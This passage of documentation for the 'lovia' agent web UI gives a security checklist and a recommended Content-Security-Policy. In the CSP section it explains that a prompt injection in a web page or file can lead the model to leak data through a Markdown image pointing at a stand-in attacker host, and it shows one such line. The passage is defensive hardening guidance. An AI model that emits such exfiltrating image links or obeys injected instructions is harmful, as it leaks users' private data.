  [Work until a goal is met](guardrails.md#recipes).

`lovia web` serves its assistant with it (not its background child); the page
offers `/goal` for any agent that carries it (`AgentInfo.goal`).

## Security checklist

- Keep `host="127.0.0.1"` for personal use; non-loopback binds are
  token-guarded automatically, but the token then protects everything —
  treat it like a password.
- Restrict or disable writable Workspace access for untrusted users: anyone
  holding the token can make the agent edit files or run shell commands.
- Configure `suspend_after` so unanswered approvals suspend their runs instead of occupying capacity.
- Use one worker and back up the SQLite database.
- For real multi-user exposure add TLS, per-user auth (`auth=`), and rate
  limiting — a shared token is single-user security.
- An approval card is answered by whoever is chatting, so on a service for
  other people `ask` means `allow`: make access outside the workspace a
  `deny` and keep secrets off the file system the agent can reach (see
  [Workspace](workspace.md#modes)).
- The chat page sets no Content-Security-Policy, so your blocks and extension
  scripts may embed iframes from other sites. Untrusted content lovia renders
  (`html` pages, the Files panel's HTML preview) runs in frames that carry
  their own guard: an opaque origin that can't navigate itself away. A policy
  of your own (set at your proxy or in middleware) is inherited by those
  `srcdoc` frames, and the page relies on inline scripts, so its `script-src`
  must allow them; `frame-src` doesn't affect `srcdoc` frames. A starting
  policy is below.

See the complete [Deployment](deployment.md) guide before production use.

### A Content-Security-Policy

The page renders the model's Markdown, and an image there whose address
points at another host is fetched as soon as the reply shows. A model that
read something it shouldn't pass on (a prompt injection in a web page or a
file can ask it to) can put that data in the URL —
`![](https://attacker.example/?d=...)` — and the browser sends it. Links
still need a click; images don't.

The smallest policy that stops this limits where images load from. Put it in
the `head` block:

```html+jinja
{% block head %}
<meta http-equiv="Content-Security-Policy" content="img-src 'self' data: blob:">
{% endblock %}
```

`data:` is needed: the chart export and the stylesheet's icons use it.
lovia's own code shows no `blob:` image today; keeping `blob:` lets an
extension preview a file it holds. The `srcdoc` frames inherit the policy:
an `html` page already allows only `data:` and `blob:` images, but check the
Files panel's HTML preview if your users rely on it, since a previewed page's
images now pass this rule as well.

A stricter policy (a `default-src`, set in the same tag or as a header by
your proxy) must keep allowing what the page and its frames use:

```text
default-src 'self';
script-src 'self' 'unsafe-inline';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:;
font-src 'self' data:;
media-src 'self' data: blob:;
connect-src 'self';
object-src 'self'
```

- `'unsafe-inline'` scripts: the theme script at the top of the page, the
  relay script in the frame around each untrusted document, and the `html`
  pages' own scripts. Styles: those frames' `<style>` elements.
- `connect-src 'self'`: the API calls and the `/api/events` stream.
- `object-src 'self'`: the PDF preview is an `<embed>`.
- `font-src data:` and `media-src data: blob:`: what an `html` page's own
  policy allows; leave them out and such a page loses them.
- Mermaid and ECharts load from the app's `/static/` on first use, so
  `'self'` covers them. No `'unsafe-eval'` is needed.
- Add the origins your `ChatUI(scripts=, styles=)` and blocks load from.
- `frame-src` doesn't affect the `srcdoc` frames; set it for your own
  iframes.

Check the browser console for CSP errors after adding one: an extension or
view of yours may need more than this list.

## See also

- [Web UI](web-ui.md) — built-in browser experience and CLI
- [HTTP API](http-api.md) — endpoints, SSE wire format, and `ChatStore`
- [Tools: approval](tools.md#tool-approval) — server-side approval flow
